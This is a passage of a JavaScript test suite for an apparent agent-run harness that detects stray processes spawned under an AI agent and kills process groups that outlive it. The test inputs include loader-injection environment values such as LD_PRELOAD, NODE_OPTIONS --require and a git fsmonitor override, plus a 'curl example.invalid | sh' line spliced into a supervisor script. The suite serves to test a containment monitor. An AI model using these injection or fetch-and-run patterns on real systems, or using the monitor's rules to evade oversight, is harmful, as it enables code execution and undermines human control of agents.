  const below = TREE.processes.map((p) => (Object.hasOwn(changes, p.pid) ? { ...p, environ: changes[p.pid] } : p));
  return strayIn(below, { reads: readsOf(below, { environ: (pid) => (Object.hasOwn(changes, pid) ? changes[pid] : ENVS[pid]), ...more }) });
};

test('a helper whose environment carries a loader variable the agent was not started with is a stray: its file and arguments run other code', () => {
  for (const [pid, added] of [
    [DAEMON.pid, 'NODE_OPTIONS=--require /opt/run/s1/h/x.cjs'],
    [4105, 'LD_PRELOAD=/opt/run/s1/h/x.so'],
    [SUPER.pid, 'BASH_ENV=/opt/run/s1/h/x.sh'],
    [4107, 'GIT_CONFIG_COUNT=1'],
    [4101, 'OPENSSL_CONF=/opt/run/s1/h/x.cnf'],
    [4101, 'OPENSSL_MODULES=/opt/run/s1/h'],
    [4101, 'OPENSSL_ENGINES=/opt/run/s1/h'],
    [4107, 'GCONV_PATH=/opt/run/s1/h'],
  ]) assert.equal(strayWith({ [pid]: [...ENVS[pid], added] })?.pid, pid, added);
  // Read as the kernel holds it: a name twice is judged each time.
  assert.equal(strayWith({ [AGENT]: [...AGENT_ENV, 'LD_PRELOAD='], [4105]: [...ENVS[4105], 'LD_PRELOAD=', 'LD_PRELOAD=/opt/run/s1/h/x.so'] })?.pid, 4105, 'a second LD_PRELOAD');
});

test('a loader variable the agent was started with, with the same value, is the agent\'s own and no stray; with another value it is', () => {
  const own = ['NODE_OPTIONS=--max-old-space-size=512', 'LD_LIBRARY_PATH=/opt/agent/lib'];
  // The daemon carries both as the agent has them; the watchdog, under `env -i`, carries neither.
  assert.equal(strayWith({ [AGENT]: [...AGENT_ENV, ...own], [DAEMON.pid]: [...ENVS[DAEMON.pid], ...own] }), undefined);
  assert.equal(strayWith({ [AGENT]: [...AGENT_ENV, ...own], [DAEMON.pid]: [...ENVS[DAEMON.pid], 'NODE_OPTIONS=--max-old-space-size=512 --require /opt/run/s1/h/x.cjs', own[1]] })?.pid, DAEMON.pid);
});

test('a loader variable a helper\'s entry pins is that helper\'s with its exact value only, and an environment that cannot be read is no helper\'s', () => {
  const git = byPid(4106);
  assert.equal(strayWith({ [git.pid]: [...AGENT_ENV, `GIT_CONFIG_PARAMETERS=${GIT_CONFIG} 'core.fsmonitor=/opt/run/s1/h/x.sh'`] })?.pid, git.pid, 'another value');
  assert.equal(strayIn(TREE.processes, { helpers: RESOLVED.map((h) => (h.name === 'git-top' ? { ...h, env: undefined } : h)) })?.pid, git.pid, 'not pinned');
  assert.equal(strayWith({ [DAEMON.pid]: undefined })?.pid, DAEMON.pid, 'unreadable, and it still runs');
  assert.equal(strayWith({ 4107: undefined }, { ended: (pid) => pid === 4107 }), undefined, 'unreadable, and it ended while the walk read it');
});

// A host may leave its shell 0711: its user executes it and cannot read it, and the kernel then refuses that user the
// file and the environment of each process that runs it.
const SEALED = RESOLVED.map((h) => (h.program === '/bin/sh' ? { ...h, sealed: true } : h));
const unread = () => ({ exe: undefined, file: undefined, environ: undefined, sealed: true });
const shut = (...more) => [...TREE.processes.map((p) => (p.argv[0] === '/bin/sh' ? { ...p, ...unread() } : p)), ...more];

test('a helper whose program this user may execute and not read is matched by its parent and exact arguments, and what it starts as any other', () => {
  assert.ok(shut().filter((p) => p.sealed).length >= 2, 'the supervisor and the watchdog');
  assert.equal(strayIn(shut(), { helpers: SEALED }), undefined);
  assert.deepEqual(among(shut(), SEALED).get(SUPER.pid), ['supervisor']);
  assert.equal(strayIn(shut(), { helpers: RESOLVED })?.pid, SUPER.pid, 'an entry whose program can be read must be read');
});

test('a process whose file and environment are refused is no helper with other arguments, under another parent, or of a program that can be read', () => {
  const change = (pid, more) => shut().map((p) => (p.pid === pid ? { ...p, ...more } : p));
  const cases = [
    ['another script', change(SUPER.pid, { argv: SUPER.argv.map((arg, i) => (i === 2 ? 'id' : arg)) }), SUPER.pid],
    ['one argument more', change(SUPER.pid, { argv: [...SUPER.argv, 'x'] }), SUPER.pid],
    ['one argument less', change(SUPER.pid, { argv: SUPER.argv.slice(0, -1) }), SUPER.pid],
    ['the watchdog started by the agent', change(WATCH.pid, { parent: AGENT }), WATCH.pid],
    ['the daemon, whose Node can be read', change(DAEMON.pid, unread()), DAEMON.pid],
    ['a shell the daemon starts', shut({ pid: 4999, parent: DAEMON.pid, argv: ['/bin/sh', '-c', 'id'], ...unread() }), 4999],
  ];
  for (const [what, below, pid] of cases) assert.equal(strayIn(below, { helpers: SEALED })?.pid, pid, what);
  const unsaid = change(SUPER.pid, { sealed: undefined });
  assert.equal(strayIn(unsaid, { helpers: SEALED })?.pid, SUPER.pid, 'not read for another reason than a refusal');
  const loaded = change(DAEMON.pid, { environ: [...AGENT_ENV, 'NODE_OPTIONS=--require=/tmp/x.js'] });
  assert.equal(strayIn(loaded, { helpers: SEALED })?.pid, DAEMON.pid, 'what a sealed helper starts has its environment read');
});

test('a program at mode 0111 on this host: its process reads as refused and is the helper its entry names; at 0555 it is read', { skip: (!LINUX && 'reads /proc (Linux)') || (process.getuid?.() === 0 && 'root reads any file') || (!existsSync('/bin/sleep') && 'needs /bin/sleep') }, async (t) => {
  for (const mode of [0o111, 0o555]) {
    const program = join(scratch(), 'sleep');
    copyFileSync(realpathSync('/bin/sleep'), program);
    fs.chmodSync(program, mode);
    const helpers = resolveHelpers([{ name: 'sleeper', parent: 'agent', program, argv: ['sleep', '30'] }]);
    const sealed = mode === 0o111;
    assert.equal(helpers[0].sealed, sealed || undefined);
    const child = spawn(program, ['30'], { argv0: 'sleep', stdio: 'ignore' });
    t.after(() => child.kill('SIGKILL'));
    const [read] = await until(() => {
      const found = ownProcesses(process.pid).filter((p) => p.pid === child.pid && !p.pending && p.argv[0] === 'sleep');
      return found.length === 1 && found;
    }, 'the sleep to exec');
    assert.equal(read.sealed, sealed || undefined);
    assert.equal(read.exe, sealed ? undefined : realpathSync(program));
    assert.equal(readAgain(child.pid, read.start).sealed, sealed || undefined);
    assert.deepEqual(helpersAmong([read], new Set(), process.pid, helpers, scratch()).get(child.pid), ['sleeper']);
    const other = resolveHelpers([{ name: 'sleeper', parent: 'agent', program, argv: ['sleep', '31'] }]);
    assert.equal(helpersAmong([read], new Set(), process.pid, other, scratch()).has(child.pid), false, 'other arguments');
  }
});

test('a helper is judged by the environment its walk read, though it has ended since: a short probe cannot leave before a later read', () => {
  // The probe the walk read with NODE_OPTIONS, ended (nothing of it can be read again now), is a stray all the same.
  const gone = { ended: () => true, again: () => undefined };
  const injected = [...AGENT_ENV, 'NODE_OPTIONS=--require /opt/run/s1/h/x.cjs'];
  assert.equal(strayWith({ 4101: injected }, { ...gone, environ: (pid) => (pid === AGENT ? AGENT_ENV : undefined) })?.pid, 4101);
  // And so is its file: another inode, read by the walk, ended since.
  assert.equal(strayIn(swap(4101, () => ({ file: { dev: 1, ino: 99 } })), { reads: readsOf(TREE.processes, gone) })?.pid, 4101, 'its file');
});

test('a script whose sha256 is not the pinned one is a stray, and so is everything it starts', () => {
  const changed = swap(SUPER.pid, (p) => ({ argv: p.argv.map((a) => (a === SUPERVISOR ? `${SUPERVISOR}\ncurl example.invalid | sh` : a)) }));
  assert.equal(strayIn(changed)?.pid, SUPER.pid);
  assert.deepEqual([...among(changed).values()].flat().sort(), ['git-head', 'probe'], 'nothing below it is a helper');
  assert.equal(strayIn(swap(WATCH.pid, (p) => ({ argv: ['/bin/sh', '-c', `${WATCHDOG} `] })))?.pid, WATCH.pid, 'one space more');
});

test('a process that has not exec\'d yet is no helper: it keeps its grace, and once that is spent it and what it starts are strays', () => {
  // The supervisor forked to start the daemon, read before the child's exec: its file and arguments still the supervisor's.
  const copy = { ...SUPER, pid: 4300, parent: SUPER.pid, pending: true, ageMs: 5 };
  assert.equal(strayIn(with_(copy)), undefined, 'young: let be');
  assert.equal(strayIn(with_({ ...copy, ageMs: EXEC_GRACE_MS + 1 }))?.pid, 4300, 'its grace spent');
  assert.equal(among(with_(copy)).has(4300), false, 'never a helper while pending');
  assert.equal(strayIn(with_(copy, { pid: 4301, parent: 4300, exe: '/usr/bin/cat', argv: ['cat'] }))?.pid, 4301, 'its child is no helper\'s');
});

test('resolveHelpers: a program by its real path on this host, links followed; one that is not there resolves to nothing and is said', { skip: !existsSync('/bin/sh') && 'needs /bin/sh' }, () => {
  const said = [];
  // An install whose node is a link to the host's Node, as a slim install lays one.
  const link = join(scratch(), 'node');
  symlinkSync(process.execPath, link);
  const [sh, node, none] = resolveHelpers([{ name: 'sh', parent: 'agent', program: '/bin/sh', argv: ['/bin/sh'] }, { name: 'node', parent: 'agent', program: link, argv: [link] }, { name: 'none', parent: 'agent', program: '/nonexistent/agentrun-helper', argv: ['x'] }], (message, fields) => said.push({ message, fields }));
  assert.equal(sh.exe, realpathSync('/bin/sh'));
  assert.equal(node.exe, realpathSync(process.execPath), 'the host\'s Node, the file the kernel names');
  assert.equal(none.exe, undefined);
  assert.equal(said.length, 1);
  assert.match(said[0].message, /not on this host/);
  assert.deepEqual(said[0].fields, { helper: 'none', program: '/nonexistent/agentrun-helper' });
});

/** What the watch saw: `groups` (id to [its session, [pid, start] pairs]) and the sessions made below the launch. */
const seenOf = (groups, sessions) => ({ groups: new Map(Object.entries(groups).map(([id, [session, members]]) => [Number(id), { session, members: new Map(members), leader: new Map(members).get(Number(id)) }])), sessions: new Set(sessions) });
/** `seen`'s groups as [id, session, [pid, start] pairs]. */
const groupsIn = (seen) => [...seen.groups].map(([id, group]) => [id, group.session, [...group.members]]);

test('endGroups: a group is ended whole while it holds a process, each in the session it was read in, one made below the launch; and each member still itself, one by one, either way', () => {
  const proc = scratch();
  // Group 50 as seen: in session 50, made below the launch; 50 (started at 700) and 51 (started at 710) read in it.
  const ended = (now, seen = seenOf({ 50: [50, [[50, 700], [51, 710]]] }, [50])) => {
    const killed = [];
    endGroups(seen, { ...procAt(proc, now), kill: (pid, signal) => killed.push([pid, signal]) });
    assert.ok(seen.groups.size > 0, 'kept: a signal sent does not say it ended');
    return killed;
  };
  assert.deepEqual(ended({ 50: [50, 700], 51: [50, 710] }), [[-50, 'SIGKILL'], [50, 'SIGKILL'], [51, 'SIGKILL']], 'both run, in it still');
  assert.deepEqual(ended({ 51: [50, 710] }), [[-50, 'SIGKILL'], [51, 'SIGKILL']], 'its leader ended, a member in it still');
  assert.deepEqual(ended({ 50: [50, 700], 51: [50, 710], 60: [50, 950] }), [[-50, 'SIGKILL'], [50, 'SIGKILL'], [51, 'SIGKILL']], 'a process in its session never read (forked twice, its parent gone): the launch\'s, the group whole');
  assert.deepEqual(ended({ 50: [50, 700], 51: [70, 710, 50] }), [[-50, 'SIGKILL'], [50, 'SIGKILL'], [51, 'SIGKILL']], 'a member gone to a group of its own in the same session (its parent ended, so the group no longer reaches it): it too, by its pid');
  assert.deepEqual(ended({ 60: [50, 950] }), [[-50, 'SIGKILL']], 'its members ended, a child they left in it: the group whole');
  assert.deepEqual(ended({ 50: [50, 900, 77], 60: [50, 950, 77] }), [], 'the id another session\'s now: left alone');
  assert.deepEqual(ended({ 50: [50, 700, 77], 51: [50, 710, 77] }), [[50, 'SIGKILL'], [51, 'SIGKILL']], 'read in another session than the group was: each member, never the group');
  assert.deepEqual(ended({ 50: [50, 700], 51: [50, 710] }, seenOf({ 50: [50, [[50, 700], [51, 710]]] }, [])), [[50, 'SIGKILL'], [51, 'SIGKILL']], 'its session not made below the launch: each member, never the group');
  assert.deepEqual(ended({ 51: [51, 710] }), [[51, 'SIGKILL']], 'its member left for a group of its own: it alone');
  assert.deepEqual(ended({ 1: [1, 1] }, seenOf({ 1: [1, [[1, 1]]], [process.pid]: [process.pid, [[process.pid, 1]]] }, [1, process.pid])), [], 'never init\'s group, nor this process\'s');
  // groupsSeen: every group a process read is in, each process a member with its start, and each session one leads; one
  // no longer read and ended is dropped, and so is a group with none left.
  const { read } = procAt(proc, {});
  const seen = seenOf({}, []);
  groupsSeen([{ pid: 70, parent: 1, argv: ['x'], group: 70, session: 70, start: 5 }, { pid: 71, parent: 70, argv: ['y'], group: 70, session: 70, start: 6 }, { pid: 72, parent: 1, argv: ['z'], group: 72, session: 1 }], seen, { proc, read });
  assert.deepEqual(groupsIn(seen), [[70, 70, [[70, 5], [71, 6]]]], 'a process read with no start is no member');
  assert.deepEqual([...seen.sessions], [70], 'the session 70 leads; not one 72 is in and does not lead');
  groupsSeen([{ pid: 71, parent: 1, argv: ['y'], group: 70, session: 70, start: 6 }], seen, { proc, read });
  assert.deepEqual([...seen.groups.get(70).members], [[71, 6]], 'its leader, ended, dropped; its member kept');
  groupsSeen([], seen, procAt(proc, { 71: [70, 6] }));
  assert.deepEqual([...seen.groups.get(70).members], [[71, 6]], 'a member no walk reaches, still the process read, kept');
  groupsSeen([], seen, procAt(proc, {}));
  assert.equal(seen.groups.size, 0, 'a group with no process left in it goes');
  // launchSeen: the launch's group, and its session only when it leads it (an agent started in a session of its own).
  const at = (session) => launchSeen(100, procAt(proc, { 100: [100, 10, session] }));
  assert.deepEqual([at(100)].map(({ start, seen: s }) => [start, groupsIn(s), [...s.sessions]]), [[10, [[100, 100, [[100, 10]]]], [100]]]);
  assert.deepEqual([...at(4).seen.sessions], [], 'a session it does not lead is the runner\'s');
});

test('groupsSeen: a group whose members read have all ended is kept while a process stays in it, in its session, from one read of the host to the next, at most one each 2 s; the first read that finds it empty forgets it', () => {
  const proc = scratch();
  // Group 80, in session 80: its supervisor (started at 5) read in it. Each look at `ms` on the clock.
  let scans = 0;
  const look = (seen, now, ms = 0) => {
    const at = procAt(proc, now);
    groupsSeen([], seen, { ...at, list: () => ((scans += 1), at.list()), clock: () => ms });
  };
  const seen = seenOf({ 80: [80, [[80, 5]]] }, [80]);
  look(seen, { 80: [80, 5] }, 0);
  assert.equal(scans, 0, 'no read of the host while each group kept has a member read running');
  // The supervisor ended; the sleep it started between two looks (90) is still in its group, its parent gone.
  look(seen, { 90: [80, 9] }, 100);
  assert.deepEqual([groupsIn(seen), scans], [[[80, 80, [[90, 9]]]], 1], 'kept, with one read of the host, the sleep a member of it');
  for (const ms of [200, 600, 1100, 1600, 2099]) look(seen, { 90: [80, 9] }, ms);
  assert.deepEqual([groupsIn(seen), scans], [[[80, 80, [[90, 9]]]], 1], 'five more looks: the host not read again');
  // It ends as it leaves one more there (91), then that one ends.
  look(seen, { 91: [80, 20] }, 2100);
  assert.deepEqual([groupsIn(seen), scans], [[[80, 80, [[91, 20]]]], 2], '2 s past that read the host is read again: the next one a member');
  look(seen, {}, 2200);
  assert.deepEqual([groupsIn(seen), scans], [[[80, 80, []]], 2], 'empty within 2 s of that read: kept until the next');
  look(seen, {}, 4100);
  assert.deepEqual([groupsIn(seen), scans], [[], 3], 'the first read that finds it empty forgets it');
  // Forgotten, its id is left alone once another process holds it (the id taken again).
  const killed = [];
  const kill = (pid, signal) => killed.push([pid, signal]);
  endGroups(seen, { ...procAt(proc, { 80: [80, 50], 81: [80, 51] }), kill });
  assert.deepEqual(killed, [], 'its id taken again once it was empty: left alone');
  // A read that finds its id held only by another session's process forgets it too, and nothing of it is ended.
  const other = seenOf({ 80: [80, [[80, 5]]] }, [80]);
  look(other, { 90: [80, 9, 77] });
  assert.deepEqual(groupsIn(other), [], 'its id held by a process of another session: forgotten');
  endGroups(other, { ...procAt(proc, { 90: [80, 9, 77] }), kill });
  assert.deepEqual(killed, [], 'and left alone');
});

test('ownProcesses: a process whose arguments cannot be read is left out; strict, a read that fails for want of a file or memory throws, and one of a process that ended does not', { skip: !LINUX && 'reads /proc (Linux)' }, (t) => {
  const child = spawn(process.execPath, ['-e', 'setTimeout(() => {}, 30_000)']);
  t.after(() => child.kill('SIGKILL'));
  const reading = (code) => (path) => {
    if (path === `/proc/${child.pid}/cmdline` && code) throw Object.assign(new Error(code), { code });
    return readFileSync(path, 'utf8');
  };
  const found = (code, strict) => ownProcesses(process.pid, { read: reading(code), strict }).some((p) => p.pid === child.pid);
  assert.equal(found(undefined, true), true, 'read: there');
  for (const code of ['EMFILE', 'ENFILE', 'ENOMEM']) {
    assert.equal(found(code, false), false, `${code}: left out`);
    assert.throws(() => found(code, true), { code }, `${code}, strict: thrown`);
  }
  for (const code of ['ENOENT', 'ESRCH']) assert.equal(found(code, true), false, `${code}, strict: ended, left out`);
});

test('groupsSeen: a read of the host that fails (EMFILE, ENFILE), whole or for one process, keeps each group kept, and the next read 2 s on that succeeds forgets an empty one; a member whose stat cannot be read is kept', () => {
  const proc = scratch();
  const failing = (code) => () => { throw Object.assign(new Error(code), { code }); };
  let scans = 0;
  const look = (seen, now, ms, list) => {
    const at = procAt(proc, now);
    groupsSeen([], seen, { ...at, list: () => ((scans += 1), (list ?? at.list)()), clock: () => ms });
  };
  // Group 80, its supervisor ended, nothing in it: a read that fails keeps it, and is not taken again within 2 s.
  const seen = seenOf({ 80: [80, [[80, 5]]] }, [80]);
  assert.doesNotThrow(() => look(seen, {}, 0, failing('EMFILE')));
  assert.deepEqual([groupsIn(seen), scans], [[[80, 80, []]], 1], 'the host unread: kept');
  look(seen, {}, 1000, failing('ENFILE'));
  assert.deepEqual([groupsIn(seen), scans], [[[80, 80, []]], 1], 'within 2 s of that read: not read again, kept');
  // Listed, but one process's stat fails with EMFILE: no group is known empty.
  const { read } = procAt(proc, {});
  const partly = (path) => (path === join(proc, '90', 'stat') ? failing('EMFILE')() : read(path));
  groupsSeen([], seen, { proc, read: partly, list: () => [90], clock: () => 2100 });
  assert.deepEqual(groupsIn(seen), [[80, 80, []]], 'a process unread: kept');
  look(seen, {}, 4200);
  assert.deepEqual(groupsIn(seen), [], 'the next read 2 s on that succeeds finds it empty and forgets it');
  // A member no walk reaches whose stat read fails for another reason than its end is kept; one gone (ENOENT) is not.
  const members = seenOf({ 70: [70, [[70, 5], [71, 6]]] }, [70]);
  const emfile = (path) => (path === join(proc, '71', 'stat') ? failing('EMFILE')() : procAt(proc, { 70: [70, 5] }).read(path));
  groupsSeen([], members, { proc, read: emfile, list: () => [70] });
  assert.deepEqual(groupsIn(members), [[70, 70, [[70, 5], [71, 6]]]], 'its stat unread (EMFILE): kept');
  groupsSeen([], members, procAt(proc, { 70: [70, 5] }));
  assert.deepEqual(groupsIn(members), [[70, 70, [[70, 5]]]], 'gone (ENOENT): dropped');
  // A process hidden from us (hidepid: EPERM, EACCES) is another user's, and one ended and not yet reaped holds nothing:
  // neither keeps a group. Its id taken again by another session's leader since is then left alone.
  for (const code of ['EPERM', 'EACCES', 'zombie']) {
    const empty = seenOf({ 80: [80, [[80, 5]]] }, [80]);
    const one = (path) => (code === 'zombie' ? '1 (x) Z 1 80 80 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 6 0 0' : failing(code)(path));
    groupsSeen([], empty, { proc, read: (path) => (path === join(proc, '1', 'stat') ? one(path) : read(path)), list: () => [1] });
    assert.deepEqual(groupsIn(empty), [], code);
    const killed = [];
    endGroups(empty, { ...procAt(proc, { 80: [80, 999] }), kill: (pid) => killed.push(pid) });
    assert.deepEqual(killed, [], `${code}: another's group`);
  }
  // endedSince says the same: a stat that cannot be read for another reason does not say a process ended.
  assert.equal(endedSince(71, 6, proc, emfile), false, 'EMFILE');
  assert.equal(endedSince(71, 6, proc, procAt(proc, {}).read), true, 'ENOENT');
});

test('a kept process that ended and was never reaped is neither walked nor signalled, and the end is done; one whose first thread alone ended still runs', { skip: (!LINUX && 'reads /proc (Linux)') || (!existsSync('/bin/sleep') && 'needs /bin/sleep') }, async (t) => {
  // The shell becomes a sleep that never reaps the child it started before.
  const parent = spawn('/bin/sh', ['-c', 'sleep 0.1 & exec sleep 30'], { stdio: 'ignore' });
  t.after(() => parent.kill('SIGKILL'));
  const fields = (pid) => readFileSync(`/proc/${pid}/stat`, 'utf8').replace(/^.*\) /s, '').split(' ');
  const pid = await until(() => readFileSync(`/proc/${parent.pid}/task/${parent.pid}/children`, 'utf8').trim().split(' ').map(Number).find((child) => child && fields(child)[0] === 'Z'), 'a child ended and not reaped');
  const [group, session] = fields(pid).slice(2, 4).map(Number);
  const seen = () => seenOf({ [group]: [session, [[pid, startOf(pid)]]] }, []);
  assert.deepEqual(ownProcesses(undefined, { also: keptIn(seen()) }), [], 'not walked');
  const sent = [];
  const kept = seen();
  assert.equal(endBelow(0, undefined, kept, { kill: (...signal) => sent.push(signal) }), true, 'nothing left to end');
  assert.deepEqual([sent, groupsIn(kept)], [[], [[group, session, []]]], 'its group kept by the parent that runs, with no member');
  // The same entry with a second thread still running (stat's field 20): walked, and not taken for ended.
  const threaded = (path) => readFileSync(path, 'utf8').replace(/^(.*\) Z(?: \S+){16}) 1 /s, '$1 2 ');
  assert.deepEqual(ownProcesses(undefined, { also: keptIn(seen()), read: threaded }).map((p) => p.pid), [pid]);
  assert.deepEqual([endedSince(pid, startOf(pid)), endedSince(pid, startOf(pid), '/proc', threaded)], [true, false]);
});

test('ownProcesses: a kept process that has ended takes no place of the most a look reads', () => {
  const proc = scratch();
  const also = [[50, 5], [51, 6]].map(([pid, start]) => ({ pid, start }));
  assert.deepEqual(ownProcesses(undefined, { ...procAt(proc, { 50: [50, 5] }), strict: true, cap: 1, also }).map((p) => p.pid), [50], '51 gone: one runs, the most');
  assert.throws(() => ownProcesses(undefined, { ...procAt(proc, { 50: [50, 5], 51: [50, 6] }), strict: true, cap: 1, also }), /more than 1 processes/, 'both run: the control');
});

test('helpersAmong: a helper that ended and that its parent has not reaped is the helper it was; one never matched while it ran is not', () => {
  const origins = new Map();
  const STARTED = TREE.processes.map((p) => ({ ...p, start: p.pid }));
  const daemons = (below, known) => helpersAmong(walked(below), WAY, AGENT, RESOLVED, TREE.home, readsOf(below, { ended: (pid) => pid === DAEMON.pid }), known).get(DAEMON.pid);
  const was = daemons(STARTED, origins);
  assert.ok(was?.length > 0);
  // A zombie shows no file and no arguments.
  const ended = (change = {}) => STARTED.map((p) => (p.pid === DAEMON.pid ? { ...p, exe: undefined, file: undefined, argv: [], pending: true, ...change } : p));
  assert.deepEqual(daemons(ended(), new Map(origins)), was);
  assert.deepEqual(daemons(ended(), origins) && daemons(ended(), origins), was, 'at each look after');
  assert.equal(daemons(ended(), new Map()), undefined, 'never matched');
  assert.equal(daemons(ended({ start: 9 }), new Map(origins)), undefined, 'its pid another process\'s');
});

test('groupsSeen: a group read again in another session keeps the members read in it; one that left for a group of its own, its parent gone, is still ended by its pid', () => {
  const proc = scratch();
  // Group 50, in session 40 made below the launch: its leader 50 (started at 700) and 51 (started at 710) read in it.
  const seen = seenOf({ 50: [40, [[50, 700], [51, 710]]] }, [40]);
  // 51 moves to group 70 and its parent ends; 50 moves to another group, then leads a session of its own, so group 50
  // shows up again in session 50.
  const now = { 50: [50, 700, 50], 51: [70, 710, 40] };
  groupsSeen([{ pid: 50, parent: 1, argv: ['x'], group: 50, session: 50, start: 700 }], seen, procAt(proc, now));
  assert.deepEqual(groupsIn(seen), [[50, 50, [[50, 700], [51, 710]]]], 'its new session, its members kept');
  const killed = [];
  endGroups(seen, { ...procAt(proc, now), kill: (pid, signal) => killed.push([pid, signal]) });
  assert.deepEqual(killed, [[-50, 'SIGKILL'], [50, 'SIGKILL'], [51, 'SIGKILL']], 'the group in its new session whole, and 51 by its pid');
});

test('endGroups: the host cannot be listed (EMFILE): each member read is still ended by its pid, and the error is thrown on', () => {
  const proc = scratch();
  const seen = seenOf({ 50: [50, [[50, 700], [51, 710]]] }, [50]);
  const killed = [];
  const emfile = () => { throw Object.assign(new Error('EMFILE'), { code: 'EMFILE' }); };
  assert.throws(() => endGroups(seen, { ...procAt(proc, { 50: [50, 700], 51: [50, 710] }), list: emfile, kill: (pid, signal) => killed.push([pid, signal]) }), /EMFILE/);
  assert.deepEqual([killed, seen.groups.size], [[[50, 'SIGKILL'], [51, 'SIGKILL']], 1], 'each member by its pid; the group kept, for the next try');
});

test('watchedLook: a look that throws, as a timer runs it, trips the run with why and throws nothing out of the timer', async () => {
  const trips = [];
  const look = watchedLook(() => { throw Object.assign(new Error('EMFILE: too many open files, scandir \'/proc\''), { code: 'EMFILE' }); }, 'the agent', (words, fields) => trips.push([words, fields]));
  // Two looks, each run by a timer as the watch runs it: a throw out of one would end this process (an uncaught
  // exception, which fails the row).
  for (let i = 0; i < 2; i += 1) await new Promise((resolve) => setTimeout(() => {
    resolve();
    look();
  }, 1));
  await new Promise((resolve) => setImmediate(resolve));
  assert.equal(trips.length, 2, 'each look that throws hands the trip why (the run says it once)');
  assert.match(trips[0][0], /^the watch of the processes below the agent failed \(EMFILE: too many open files, scandir '\/proc'\), so what it starts cannot be judged$/);
  assert.deepEqual(trips[0][1], { error: 'EMFILE: too many open files, scandir \'/proc\'' });
  // A trip that throws, and a `say` that cuts what it says, stay in it too; a look that throws nothing trips nothing.
  assert.doesNotThrow(() => watchedLook(() => { throw new Error('x'); }, 'it', () => { throw new Error('ending'); })());
  const said = [];
  watchedLook(() => { throw new Error('a key k-123'); }, 'it', (words) => said.push(words), () => 'cut')();
  assert.deepEqual(said, ['the watch of the processes below it failed (cut), so what it starts cannot be judged']);
  const none = [];
  watchedLook(() => {}, 'it', (words) => none.push(words))();
  assert.deepEqual(none, []);
});

test('endBelow: what cannot be read is kept and nothing is taken for ended: false until a later call reads that each one has', () => {
  const proc = scratch();
  // The launch (100) has ended; its helper (120), in a session of its own, runs on.
  const seen = seenOf({ 100: [100, [[100, 10]]], 120: [120, [[120, 20]]] }, [100, 120]);
  const sent = [];
  const kill = (pid, signal) => sent.push([pid, signal]);
  for (const code of ['EMFILE', 'ENFILE', 'ENOMEM']) {
    const failing = () => { throw Object.assign(new Error(code), { code }); };
    let done = false;
    try {
      done = endBelow(100, 10, seen, { proc, read: failing, list: failing, kill });
    } catch {}
    assert.equal(done, false, code);
    assert.equal(seen.groups.size, 2, `${code}: both kept`);
  }
  assert.deepEqual(sent, [], 'nothing it could not read is signalled');
  assert.equal(endBelow(100, 10, seen, { ...procAt(proc, { 120: [120, 20] }), kill }), false, 'signalled now, not yet known ended');
  assert.deepEqual(sent, [[120, 'SIGSTOP'], [-120, 'SIGKILL'], [120, 'SIGKILL'], [120, 'SIGKILL']]);
  assert.equal(endBelow(100, 10, seen, { ...procAt(proc, {}), kill }), true, 'read as gone');
  assert.equal(seen.groups.size, 0);
  assert.equal(sent.length, 4, 'and signalled no more');
  // The launch's pid taken again by another process, with a child: neither it nor what it starts is touched.
  mkdirSync(join(proc, '100', 'task', '100'), { recursive: true });
  writeFileSync(join(proc, '100', 'task', '100', 'children'), '130');
  assert.equal(endBelow(100, 10, seenOf({ 100: [100, [[100, 10]]] }, [100]), { ...procAt(proc, { 100: [100, 99], 130: [100, 100] }), kill }), true, 'its group another\'s: nothing left to end');
  assert.equal(sent.length, 4);
});

test('endBelow with hold: a child it cannot read for want of a file keeps all it reached stopped and nothing is killed, until a later call reads it or holds no more', () => {
  const proc = scratch();
  // The launch, 100, and its child 101, in a session of its own from its start and in nothing seen before.
  mkdirSync(join(proc, '100', 'task', '100'), { recursive: true });
  writeFileSync(join(proc, '100', 'task', '100', 'children'), '101');
  const now = { 100: [100, 10], 101: [101, 11] };
  const start = () => {
    const seen = seenOf({ 100: [100, [[100, 10]]] }, [100]);
    const stopped = new Map();
    const sent = [];
    return { sent, end: (hold, ...unread) => endBelow(100, 10, seen, { ...procAt(proc, now), stopped, hold, kill: (pid, signal) => sent.push(`${signal} ${pid}`), read: (path) => {
      if (unread.some((each) => path === join(proc, each))) throw Object.assign(new Error('EMFILE'), { code: 'EMFILE' });
      return procAt(proc, now).read(path);
    } }) };
  };
  const child = start();
  assert.equal(child.end(true, '101/cmdline'), 'held');
  assert.deepEqual(child.sent, ['SIGSTOP 100'], 'its parent stopped, not killed');
  assert.equal(child.end(true), false, 'read: ended now');
  assert.ok(child.sent.includes('SIGKILL 101') && child.sent.includes('SIGKILL 100'), String(child.sent));
  // Not to be read in time: what was stopped is killed, though its own stat cannot be read by then.
  const never = start();
  assert.equal(never.end(true, '101/cmdline'), 'held');
  assert.equal(never.end(false, '101/cmdline', '100/stat'), false);
  assert.ok(never.sent.includes('SIGKILL 100'), String(never.sent));
  // The launch's own stat unread: nothing below it can be walked, so that holds too.
  const launch = start();
  assert.equal(launch.end(true, '100/stat'), 'held');
  assert.deepEqual(launch.sent, []);
});

test('endBelow: each process below is stopped and killed, its start read as it is signalled; a signal or a read that fails leaves none stopped', () => {
  const proc = scratch();
  // The launch, 100 (started at 10), and below it 101, 102, 103, all in its group and session.
  mkdirSync(join(proc, '100', 'task', '100'), { recursive: true });
  writeFileSync(join(proc, '100', 'task', '100', 'children'), '101 102 103');
  const now = { 100: [100, 10], 101: [100, 11], 102: [100, 12], 103: [100, 13] };
  const run = (more = {}) => {
    const sent = [];
    const kill = (pid, signal) => {
      sent.push([pid, signal]);
      if (pid === 102) throw Object.assign(new Error('EPERM'), { code: 'EPERM' });
    };
    let thrown;
    try {
      endBelow(100, 10, seenOf({ 100: [100, [[100, 10]]] }, [100]), { ...procAt(proc, now), kill, ...more });
    } catch (error) {
      thrown = error;
    }
    return { sent, thrown, kills: sent.filter(([, s]) => s === 'SIGKILL').map(([pid]) => pid) };
  };
  const { sent, kills } = run();
  assert.deepEqual(sent.filter(([, s]) => s === 'SIGSTOP').map(([pid]) => pid), [100, 101, 102, 103], 'the launch first, then each below');
  assert.deepEqual(kills, [-100, 100, 101, 102, 103, 100, 101, 102, 103], 'the group whole and each member by its pid, then each stopped, 102\'s failure aside');
  // endGroups throws (the pid list cannot be read): every process stopped is killed all the same.
  const failed = run({ list: () => { throw new Error('EIO'); } });
  assert.match(String(failed.thrown), /EIO/);
  assert.deepEqual(failed.kills, [100, 101, 102, 103, 100, 101, 102, 103], 'each member by its pid, then each stopped: none left stopped');
